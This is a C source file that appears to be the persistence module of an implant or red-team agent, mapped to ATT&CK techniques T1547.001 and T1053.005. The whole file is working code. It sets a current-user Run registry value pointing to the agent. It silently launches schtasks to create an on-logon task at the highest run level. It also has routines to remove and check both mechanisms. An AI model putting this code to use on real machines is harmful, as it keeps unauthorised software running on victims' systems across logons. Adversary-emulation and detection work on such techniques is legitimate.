/*
 * persist.c — Persistence Implementation (M4)
 *
 * ATT&CK: T1547.001 (Registry Run Keys)
 *         T1053.005 (Scheduled Task)
 */

#include "persist.h"
#include <stdio.h>
#include <string.h>

/* ── Run Key ──────────────────────────────────────────────────────── */

static int set_run_key(const char *agent_path)
{
    HKEY hKey;
    LONG result = RegOpenKeyExA(HKEY_CURRENT_USER, PERSIST_REG_KEY,
                                0, KEY_SET_VALUE, &hKey);
    if (result != ERROR_SUCCESS) return -1;

    result = RegSetValueExA(hKey, PERSIST_REG_VALUE, 0, REG_SZ,
                            (const BYTE *)agent_path,
                            (DWORD)(strlen(agent_path) + 1));
    RegCloseKey(hKey);
    return (result == ERROR_SUCCESS) ? 0 : -1;
}

static int remove_run_key(void)
{
    HKEY hKey;
    LONG result = RegOpenKeyExA(HKEY_CURRENT_USER, PERSIST_REG_KEY,
                                0, KEY_SET_VALUE, &hKey);
    if (result != ERROR_SUCCESS) return -1;

    result = RegDeleteValueA(hKey, PERSIST_REG_VALUE);
    RegCloseKey(hKey);
    return (result == ERROR_SUCCESS) ? 0 : -1;
}

static int check_run_key(void)
{
    HKEY hKey;
    LONG result = RegOpenKeyExA(HKEY_CURRENT_USER, PERSIST_REG_KEY,
                                0, KEY_QUERY_VALUE, &hKey);
    if (result != ERROR_SUCCESS) return 0;

    result = RegQueryValueExA(hKey, PERSIST_REG_VALUE, NULL, NULL, NULL, NULL);
    RegCloseKey(hKey);
    return (result == ERROR_SUCCESS) ? 1 : 0;
}

/* ── Scheduled Task ───────────────────────────────────────────────── */

static int exec_cmd_silent(const char *cmd)
{
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));

    wchar_t wcmd[2048];
    MultiByteToWideChar(CP_ACP, 0, cmd, -1, wcmd, 2048);

    if (!CreateProcessW(NULL, wcmd, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi))
        return -1;

    WaitForSingleObject(pi.hProcess, 15000);
    DWORD exit_code = 0;
    GetExitCodeProcess(pi.hProcess, &exit_code);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    return (int)exit_code;
}

static int create_scheduled_task(const char *agent_path)
{
    char cmd[2048];
    snprintf(cmd, sizeof(cmd),
        "schtasks /Create /TN \"%s\" /TR \"\\\"%s\\\"\" "
        "/SC ONLOGON /RL HIGHEST /F",
        PERSIST_TASK_NAME, agent_path);
    return exec_cmd_silent(cmd);
}

static int delete_scheduled_task(void)
{
    char cmd[512];
    snprintf(cmd, sizeof(cmd),
        "schtasks /Delete /TN \"%s\" /F", PERSIST_TASK_NAME);
    return exec_cmd_silent(cmd);
}

static int check_scheduled_task(void)
{
    char cmd[512];
    snprintf(cmd, sizeof(cmd),
        "schtasks /Query /TN \"%s\" >nul 2>&1", PERSIST_TASK_NAME);
    return (exec_cmd_silent(cmd) == 0) ? 1 : 0;
}

/* ── Public API ───────────────────────────────────────────────────── */

int persist_enable(const char *agent_path)
{
    int ok = 0;

    if (set_run_key(agent_path) == 0) {
        printf("[persist] Run key set: %s\\%s\n", PERSIST_REG_KEY, PERSIST_REG_VALUE);
        ok++;
    } else {
        fprintf(stderr, "[persist] Run key failed\n");
    }

    if (create_scheduled_task(agent_path) == 0) {
        printf("[persist] Scheduled task created: %s\n", PERSIST_TASK_NAME);
        ok++;
    } else {
        fprintf(stderr, "[persist] Scheduled task failed\n");
    }

    return (ok == 2) ? 0 : (ok > 0) ? -1 : -2;
}

int persist_disable(void)
{
    int ok = 0;
    if (remove_run_key() == 0) ok++;
    if (delete_scheduled_task() == 0) ok++;
    return (ok == 2) ? 0 : -1;
}

int persist_status(void)
{
    int status = 0;
    if (check_run_key()) status |= 1;
    if (check_scheduled_task()) status |= 2;
    return status;
}
